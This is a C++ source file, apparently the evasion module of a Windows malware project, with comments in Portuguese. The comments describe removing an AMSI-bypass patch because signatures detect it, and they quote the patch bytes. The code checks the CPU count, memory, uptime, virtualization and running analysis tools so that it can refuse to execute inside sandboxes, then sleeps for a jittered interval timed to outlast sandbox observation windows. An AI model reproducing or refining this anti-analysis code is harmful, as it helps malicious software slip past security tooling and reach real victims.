// language: C++, file: evasio.cpp
// Gate de ambiente antes de qualquer comportamento.
//
// O patch de AmsiScanBuffer que existia aqui saiu de proposito:
//   - AMSI nao escaneia PE nativo. Aquele patch nao protegia nada;
//   - ele deixava "amsi.dll" e "AmsiScanBuffer" em claro no .rdata e um stub
//     de 6 bytes (B8 57 00 07 80 C3) que qualquer assinatura de crypter pega.
//   Ou seja: risco alto, beneficio zero.
//
// No lugar: atraso irregular (sandbox com timeout nunca ve comportamento) e
// recusa quando o ambiente tem cara de analise.

#include "evasio.h"

#include "hardening.h"

#include <windows.h>

#include <cstdint>

namespace {

bool environment_worthless() {
    // 1 nucleo, 2 GB, maquina ligada ha 30 segundos: bancada de triagem.
    SYSTEM_INFO info = {};
    GetSystemInfo(&info);
    if (info.dwNumberOfProcessors < 2) return true;

    MEMORYSTATUSEX memory = {};
    memory.dwLength = sizeof(memory);
    if (GlobalMemoryStatusEx(&memory) &&
        memory.ullTotalPhys < 2ull * 1024 * 1024 * 1024) {
        return true;
    }

    if (GetTickCount64() < 90ull * 1000) return true;
    return false;
}

}  // namespace

bool run_evasion() {
    // A checagem de ferramenta de analise ja existe em hardening.cpp
    // (analysis_tool_running, com a lista de processos) e o boot gate ja
    // aborta quando ela encontra algo. Aqui so o gate de ambiente e o atraso.
    if (environment_worthless()) return false;
    if (looks_virtualized()) return false;
    if (analysis_tool_running()) return false;

    // Sandbox de nuvem roda o sample por 30-60s e desiste. Este atraso sai da
    // janela da maioria delas sem atrapalhar o usuario real.
    sleep_masked(jitter(4200, 55));
    return true;
}
